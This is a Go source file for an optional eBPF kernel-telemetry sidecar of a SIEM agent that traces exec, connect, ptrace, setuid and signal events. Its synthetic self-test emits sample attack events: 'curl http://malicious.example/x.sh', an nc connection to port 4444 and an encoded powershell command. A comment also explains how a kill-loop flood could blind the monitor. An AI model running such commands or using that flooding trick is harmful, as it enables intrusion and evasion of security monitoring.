// ExSIEM Linux eBPF telemetry sidecar (OPTIONAL ADD-ON).
//
// A standalone, separately-distributed native helper. The ExSIEM Node.js agent
// (exsiem-ktelemetry.js) spawns this and reads its stdout as the KTEL NDJSON
// contract — one JSON kernel event per line. The agent core stays pure-JS and
// zero-dependency; this add-on is opt-in, off by default, and the agent runs
// fully without it.
//
// It loads a compiled eBPF object (embedded), attaches exec + connect syscall
// tracepoints, drains a BPF ring buffer, enriches ppid/exe from /proc, and emits
// the normalized events. If eBPF can't load (no CAP_BPF, locked-down kernel, or
// — for a sandbox — a container without ring-buffer access), it exits non-zero
// with an honest reason so the agent degrades gracefully to userland polling.
//
// AGPL-3.0-only (the embedded eBPF kernel object, bpf/*.c, is GPL-2.0 — see
// LICENSING.md).
package main

import (
	"bufio"
	"bytes"
	_ "embed"
	"encoding/binary"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	"github.com/cilium/ebpf"
	"github.com/cilium/ebpf/link"
	"github.com/cilium/ebpf/ringbuf"
	"github.com/cilium/ebpf/rlimit"
)

// The object is a build product (make bpf), never checked in. go:generate runs
// the same rule, so `go generate ./... && go test ./...` works on a clean
// checkout; without it the embed fails the build — on purpose, since a sidecar
// built without its programs must not exist.
//
//go:generate make -s bpf
//go:embed bpf/exsiem_ktel.bpf.o
var bpfObject []byte

const version = "0.3.0"

// Mirrors struct ktel_event in bpf/exsiem_ktel.bpf.c (packed, little-endian).
//
//	u32 kind, u32 pid, u32 uid, u32 rport, u32 family, u8 comm[16], u8 arg[256]
type ktelEvent struct {
	Kind   uint32
	Pid    uint32
	Uid    uint32
	Rport  uint32
	Family uint32
	Comm   [16]byte
	Arg    [256]byte
}

const (
	ktelExec    = 1
	ktelConnect = 2
	ktelExit    = 3
	ktelPtrace  = 4
	ktelSetuid  = 5
	ktelSignal  = 6
	// ktelSetuidResult is one setuid/setreuid/setresuid the kernel has
	// answered: the entry probe remembered the request per thread and the exit
	// probe reports it with the syscall's return value (AGT-15).
	ktelSetuidResult = 7
)

// The syscall a ktelSetuidResult reports (arg[0:4], KTEL_SC_* in the C).
var setuidSyscalls = map[uint32]string{1: "setuid", 2: "setresuid", 3: "setreuid"}

// errnoNames covers what setuid-family calls return (EPERM, EAGAIN, EINVAL).
var errnoNames = map[int]string{1: "EPERM", 11: "EAGAIN", 22: "EINVAL"}

// KTEL NDJSON line — matches the contract exsiem-ktelemetry.js consumes.
type ktelLine struct {
	T         string `json:"t"`
	Ts        int64  `json:"ts"`
	Pid       int    `json:"pid,omitempty"`
	Ppid      int    `json:"ppid,omitempty"`
	Comm      string `json:"comm,omitempty"`
	Exe       string `json:"exe,omitempty"`
	Args      string `json:"args,omitempty"`
	User      string `json:"user,omitempty"`
	Process   string `json:"process,omitempty"`
	Raddr     string `json:"raddr,omitempty"`
	Rport     int    `json:"rport,omitempty"`
	Proto     string `json:"proto,omitempty"`
	Direction string `json:"direction,omitempty"`
	Target    int    `json:"target,omitempty"` // ptrace/signal: target pid
	// setuid: the uid REQUESTED (a pointer so setuid(0) — the case that matters —
	// is emitted as 0 rather than dropped by omitempty), the caller's uid when it
	// asked, and the outcome. With the sys_exit_* probes attached the outcome is
	// the kernel's own return value: result "success" or "failed" with errno
	// (and the real uid after the call). Only on a host where the exit
	// tracepoints cannot attach does the entry-only fallback emit attempt:true,
	// result "unobserved" — never a guessed outcome (2.1402.0 AGT-15).
	Newuid     *int   `json:"newuid,omitempty"`
	Olduid     *int   `json:"olduid,omitempty"`
	Attempt    bool   `json:"attempt,omitempty"`
	Result     string `json:"result,omitempty"`
	Errno      *int   `json:"errno,omitempty"`
	ErrnoName  string `json:"errnoname,omitempty"`
	Syscall    string `json:"syscall,omitempty"`
	Reqruid    *int   `json:"reqruid,omitempty"` // setreuid/setresuid: -1 = leave unchanged
	Reqeuid    *int   `json:"reqeuid,omitempty"`
	Reqsuid    *int   `json:"reqsuid,omitempty"`
	Uidafter   *int   `json:"uidafter,omitempty"`   // caller's real uid once the kernel returned
	Signal     int    `json:"signal,omitempty"`     // signal: signal number
	TargetComm string `json:"targetcomm,omitempty"` // signal: target task comm
	Source     string `json:"source,omitempty"`
}

func cstr(b []byte) string {
	if i := bytes.IndexByte(b, 0); i >= 0 {
		b = b[:i]
	}
	return string(b)
}

// Best-effort /proc enrichment: ppid + real exe path + resolved username.
func procPpid(pid uint32) int {
	data, err := os.ReadFile(fmt.Sprintf("/proc/%d/stat", pid))
	if err != nil {
		return 0
	}
	// field 4 is ppid; comm (field 2) is in parens and may contain spaces —
	// split after the last ')'.
	s := string(data)
	if idx := strings.LastIndexByte(s, ')'); idx >= 0 && idx+2 < len(s) {
		fields := strings.Fields(s[idx+2:])
		if len(fields) >= 2 { // state, ppid
			if p, err := strconv.Atoi(fields[1]); err == nil {
				return p
			}
		}
	}
	return 0
}

func procExe(pid uint32) string {
	if p, err := os.Readlink(fmt.Sprintf("/proc/%d/exe", pid)); err == nil {
		return p
	}
	return ""
}

// uid→name memoization for resolveUser.
//
// resolveUser is called on EVERY decoded event, from all six decode branches, and it
// runs synchronously inside the single-threaded ring-buffer drain loop. It used to
// os.ReadFile + strings.Split the WHOLE of /etc/passwd per event. That handed any
// unprivileged local user an EDR-blinding primitive: the signal probe fires on a plain
// kill(child, SIGSTOP) (~1 µs per syscall), so a tight kill loop produces events far
// faster than the drain loop — now bottlenecked on a full file parse per event — can
// consume them. The 16 MB ring buffer fills, bpf_ringbuf_reserve starts returning NULL,
// and the attacker's REAL exec/connect/ptrace/setuid events are silently discarded.
// (Secondary: on a host with a large flattened /etc/passwd this also drove multi-GB/s
// allocation churn inside a root process.)
//
// The parse is cached for userCacheTTL and refreshed as a WHOLE — never per-miss — so a
// uid absent from /etc/passwd (LDAP/SSSD users, which resolve to the numeric fallback)
// cannot reintroduce a per-event re-read. Keyed by the uid STRING so lookup semantics are
// byte-for-byte identical to the old linear scan (first matching line wins). Cost per
// event drops from an O(file) parse to one map lookup under an uncontended mutex. A user
// created mid-window resolves numerically for at most userCacheTTL — an acceptable trade
// against silent telemetry loss.
const userCacheTTL = 60 * time.Second

var (
	userMu      sync.Mutex
	userCache   map[string]string // uid (decimal string) → username
	userCacheAt time.Time
)

func resolveUser(uid uint32) string {
	want := strconv.FormatUint(uint64(uid), 10)

	userMu.Lock()
	if userCache == nil || time.Since(userCacheAt) >= userCacheTTL {
		m := make(map[string]string)
		if data, err := os.ReadFile("/etc/passwd"); err == nil {
			for _, line := range strings.Split(string(data), "\n") {
				parts := strings.Split(line, ":")
				if len(parts) >= 3 {
					if _, dup := m[parts[2]]; !dup { // first match wins, as the old scan did
						m[parts[2]] = parts[0]
					}
				}
			}
		}
		// Cache even on read failure so a persistently unreadable /etc/passwd degrades to
		// the numeric fallback at one attempt per TTL, not one per event.
		userCache = m
		userCacheAt = time.Now()
	}
	name, ok := userCache[want]
	userMu.Unlock()

	if ok {
		return name
	}
	return want
}

func emit(w *bufio.Writer, l ktelLine) {
	l.Ts = time.Now().UnixMilli()
	l.Source = "ebpf"
	b, err := json.Marshal(l)
	if err != nil {
		return
	}
	w.Write(b)
	w.WriteByte('\n')
	w.Flush()
}

func decode(ev ktelEvent) (ktelLine, bool) {
	comm := cstr(ev.Comm[:])
	switch ev.Kind {
	case ktelExec:
		filename := cstr(ev.Arg[:])
		return ktelLine{
			T: "exec", Pid: int(ev.Pid), Ppid: procPpid(ev.Pid),
			Comm: comm, Exe: procExe(ev.Pid), Args: filename,
			User: resolveUser(ev.Uid),
		}, true
	case ktelConnect:
		var ip string
		switch ev.Family {
		case 4:
			ip = net.IP(ev.Arg[0:4]).String()
		case 6:
			ip = net.IP(ev.Arg[0:16]).String()
		}
		if ip == "" || ip == "<nil>" {
			return ktelLine{}, false
		}
		return ktelLine{
			T: "connect", Pid: int(ev.Pid), Comm: comm, Process: comm,
			Raddr: ip, Rport: int(ev.Rport), Proto: "tcp", Direction: "outbound",
			User: resolveUser(ev.Uid),
		}, true
	case ktelExit:
		return ktelLine{
			T: "exit", Pid: int(ev.Pid), Comm: comm, User: resolveUser(ev.Uid),
		}, true
	case ktelPtrace:
		return ktelLine{
			T: "ptrace", Pid: int(ev.Pid), Comm: comm, Process: comm,
			Exe: procExe(ev.Pid), Target: int(ev.Rport), User: resolveUser(ev.Uid),
		}, true
	case ktelSetuid:
		newuid, olduid := int(int32(ev.Rport)), int(ev.Uid)
		return ktelLine{
			T: "setuid", Pid: int(ev.Pid), Comm: comm, Process: comm,
			Newuid: &newuid, Olduid: &olduid, Attempt: true, Result: "unobserved",
			User: resolveUser(ev.Uid),
		}, true
	case ktelSetuidResult:
		sc, known := setuidSyscalls[binary.LittleEndian.Uint32(ev.Arg[0:4])]
		if !known {
			return ktelLine{}, false
		}
		u32 := func(off int) *int { v := int(int32(binary.LittleEndian.Uint32(ev.Arg[off : off+4]))); return &v }
		newuid, olduid := int(int32(ev.Rport)), int(ev.Uid)
		ret := int(int32(ev.Family))
		l := ktelLine{
			T: "setuid", Pid: int(ev.Pid), Comm: comm, Process: comm, Syscall: sc,
			Newuid: &newuid, Olduid: &olduid, Uidafter: u32(16),
			User: resolveUser(ev.Uid),
		}
		if sc != "setuid" {
			l.Reqruid, l.Reqeuid = u32(4), u32(8)
			if sc == "setresuid" {
				l.Reqsuid = u32(12)
			}
			// newuid is the effective uid asked for; when that is left
			// unchanged (-1), the first uid the call does ask for.
			for _, p := range []*int{l.Reqeuid, l.Reqruid, l.Reqsuid} {
				if newuid != -1 {
					break
				}
				if p != nil {
					newuid = *p
				}
			}
		}
		if ret == 0 {
			l.Result = "success"
		} else {
			e := -ret
			l.Result, l.Errno, l.ErrnoName = "failed", &e, errnoNames[e]
		}
		return l, true
	case ktelSignal:
		return ktelLine{
			T: "kill", Pid: int(ev.Pid), Comm: comm, Process: comm,
			Exe: procExe(ev.Pid), Target: int(ev.Rport), Signal: int(ev.Family),
			TargetComm: cstr(ev.Arg[:16]), User: resolveUser(ev.Uid),
		}, true
	}
	return ktelLine{}, false
}

// synthetic emits a couple of sample events so the agent-integration pipeline
// can be exercised on hosts where eBPF can't load (no BTF / no CAP_BPF /
// sandbox). Real kernel events use the identical output path.
func synthetic(w *bufio.Writer) {
	fmt.Fprintln(os.Stderr, "[exsiem-ktel] synthetic mode — emitting sample kernel events (no eBPF attach)")
	emit(w, ktelLine{T: "exec", Pid: os.Getpid(), Ppid: os.Getppid(), Comm: "powershell",
		Exe: "/usr/bin/pwsh", Args: "powershell -enc ZQ==", User: resolveUser(uint32(os.Getuid()))})
	emit(w, ktelLine{T: "connect", Pid: os.Getpid(), Comm: "nc", Process: "nc",
		Raddr: "203.0.113.9", Rport: 4444, Proto: "tcp", Direction: "outbound"})
	emit(w, ktelLine{T: "exec", Pid: os.Getpid(), Comm: "curl",
		Exe: "/usr/bin/curl", Args: "curl http://malicious.example/x.sh"})
}

func run() error {
	synth := flag.Bool("synthetic", false, "emit sample events without attaching eBPF (pipeline self-test)")
	probe := flag.Bool("probe", false, "probe eBPF support and exit (0=ok, non-zero=unsupported)")
	showVersion := flag.Bool("version", false, "print version and exit")
	flag.Parse()

	if *showVersion {
		fmt.Printf("exsiem-ktel-ebpf %s\n", version)
		return nil
	}

	w := bufio.NewWriter(os.Stdout)
	defer w.Flush()

	if *synth {
		synthetic(w)
		return nil
	}

	// Remove the memlock rlimit so the verifier can load maps/programs.
	if err := rlimit.RemoveMemlock(); err != nil {
		return fmt.Errorf("remove memlock rlimit: %w (need CAP_SYS_RESOURCE/root)", err)
	}

	spec, err := ebpf.LoadCollectionSpecFromReader(bytes.NewReader(bpfObject))
	if err != nil {
		return fmt.Errorf("load bpf spec: %w", err)
	}
	coll, err := ebpf.NewCollection(spec)
	if err != nil {
		return fmt.Errorf("load bpf into kernel: %w (%s)", err, loadFailureHint(err))
	}
	defer coll.Close()

	// Best-effort per-probe attach: a host missing one tracepoint (e.g. a
	// container that doesn't expose the syscalls group) must not disable the
	// others. We attach what we can and require at least one to succeed.
	var links []link.Link
	var attached, skipped []string
	attach := func(prog, group, tp string) {
		p := coll.Programs[prog]
		if p == nil {
			skipped = append(skipped, group+":"+tp+"(no prog)")
			return
		}
		l, err := link.Tracepoint(group, tp, p, nil)
		if err != nil {
			skipped = append(skipped, fmt.Sprintf("%s:%s(%v)", group, tp, err))
			return
		}
		links = append(links, l)
		attached = append(attached, group+":"+tp)
	}
	// attachPair attaches a syscalls enter/exit pair, or neither (returns 1/0).
	attachPair := func(enterProg, enterTp, exitProg, exitTp string) int {
		pe, px := coll.Programs[enterProg], coll.Programs[exitProg]
		if pe == nil || px == nil {
			skipped = append(skipped, "syscalls:"+enterTp+"+"+exitTp+"(no prog)")
			return 0
		}
		lx, err := link.Tracepoint("syscalls", exitTp, px, nil)
		if err != nil {
			skipped = append(skipped, fmt.Sprintf("syscalls:%s(%v)", exitTp, err))
			return 0
		}
		le, err := link.Tracepoint("syscalls", enterTp, pe, nil)
		if err != nil {
			lx.Close()
			skipped = append(skipped, fmt.Sprintf("syscalls:%s(%v)", enterTp, err))
			return 0
		}
		links = append(links, lx, le)
		attached = append(attached, "syscalls:"+enterTp+"+"+exitTp)
		return 1
	}
	attach("ktel_exec", "sched", "sched_process_exec")    // T1059 exec
	attach("ktel_connect", "sock", "inet_sock_set_state") // T1071 connect
	attach("ktel_exit", "sched", "sched_process_exit")    // lineage exit
	attach("ktel_ptrace", "syscalls", "sys_enter_ptrace") // T1003 credential access
	// T1548 privilege change. Entry probes remember each request per thread;
	// the exit probes report the kernel's verdict. Both halves or neither: an
	// entry without its exit would only fill the pending map, and an exit
	// without its entry has nothing to report. If no pair attaches, fall back
	// to the entry-only program, whose lines say the result was not observed.
	pairs := 0
	for _, sc := range []string{"setuid", "setreuid", "setresuid"} {
		pairs += attachPair("ktel_"+sc+"_enter", "sys_enter_"+sc, "ktel_"+sc+"_exit", "sys_exit_"+sc)
	}
	if pairs == 0 {
		attach("ktel_setuid", "syscalls", "sys_enter_setuid") // attempt-only fallback
	}
	attach("ktel_signal", "signal", "signal_generate") // T1562.001/T1489 kill
	if err := attachVerdict(attached, skipped); err != nil {
		return err
	}
	// --probe answers AFTER attaching. It used to return as soon as the
	// programs and maps had loaded, so a host where no tracepoint could be
	// attached — the step that actually fails in a container without the
	// syscalls group, or under a lockdown policy — was reported as supported.
	if *probe {
		for _, l := range links {
			l.Close()
		}
		fmt.Fprintln(os.Stderr, probeSummary(attached, skipped))
		return nil
	}
	if len(skipped) > 0 {
		fmt.Fprintf(os.Stderr, "[exsiem-ktel] some probes unavailable on this host (continuing): %v\n", skipped)
	}
	defer func() {
		for _, l := range links {
			l.Close()
		}
	}()

	rd, err := ringbuf.NewReader(coll.Maps["events"])
	if err != nil {
		return fmt.Errorf("open ringbuf: %w", err)
	}
	defer rd.Close()

	fmt.Fprintf(os.Stderr, "[exsiem-ktel] attached %v — streaming kernel events\n", attached)

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt, syscall.SIGTERM)
	go func() { <-sig; rd.Close() }()

	for {
		rec, err := rd.Read()
		if err != nil {
			if err == ringbuf.ErrClosed {
				return nil
			}
			continue
		}
		var ev ktelEvent
		if len(rec.RawSample) < binary.Size(&ev) {
			continue
		}
		if err := binary.Read(bytes.NewReader(rec.RawSample), binary.LittleEndian, &ev); err != nil {
			continue
		}
		if l, ok := decode(ev); ok {
			emit(w, l)
		}
	}
}

func main() {
	if err := run(); err != nil {
		fmt.Fprintf(os.Stderr, "[exsiem-ktel] FATAL: %v\n", err)
		os.Exit(1)
	}
}

// loadFailureHint says what a refused load most likely means. Every failure
// used to carry one fixed hint — "kernel must support BPF ring buffer >=5.8 and
// grant CAP_BPF" — including for a load refused with EINVAL by a root process
// on a 6.x kernel, where neither half of that sentence is the reason.
func loadFailureHint(err error) string {
	var ve *ebpf.VerifierError
	if errors.As(err, &ve) {
		return "the kernel's verifier rejected the program; its last lines are above"
	}
	switch {
	case errors.Is(err, syscall.EPERM), errors.Is(err, syscall.EACCES):
		return "permission was refused: run as root, or grant CAP_BPF and CAP_PERFMON; a locked-down kernel (lockdown=confidentiality) or a container without those capabilities also answers this way"
	case errors.Is(err, syscall.EINVAL):
		return "the kernel refused the program as such, which is not a permissions answer: this kernel may be built without BPF tracepoint programs (CONFIG_BPF_EVENTS, CONFIG_FTRACE_SYSCALLS) or without the ring buffer map (needs >= 5.8), or be a sandbox kernel that implements only part of BPF"
	case errors.Is(err, syscall.ENOSYS), errors.Is(err, syscall.ENOTSUP):
		return "this kernel has no BPF system call, or it is disabled (CONFIG_BPF_SYSCALL)"
	default:
		return "the kernel must support the BPF ring buffer (>= 5.8) and the process needs CAP_BPF"
	}
}

// attachVerdict is the rule both the stream and --probe apply once every
// tracepoint has been tried: at least one must have attached.
func attachVerdict(attached, skipped []string) error {
	if len(attached) == 0 {
		return fmt.Errorf("no tracepoints could be attached; last errors: %v", skipped)
	}
	return nil
}

// probeSummary is what --probe prints for a host that passed attachVerdict.
func probeSummary(attached, skipped []string) string {
	s := fmt.Sprintf("[exsiem-ktel] eBPF supported: programs+maps loaded, %d probe(s) attached %v", len(attached), attached)
	if len(skipped) > 0 {
		s += fmt.Sprintf("; not available on this host: %v", skipped)
	}
	return s
}
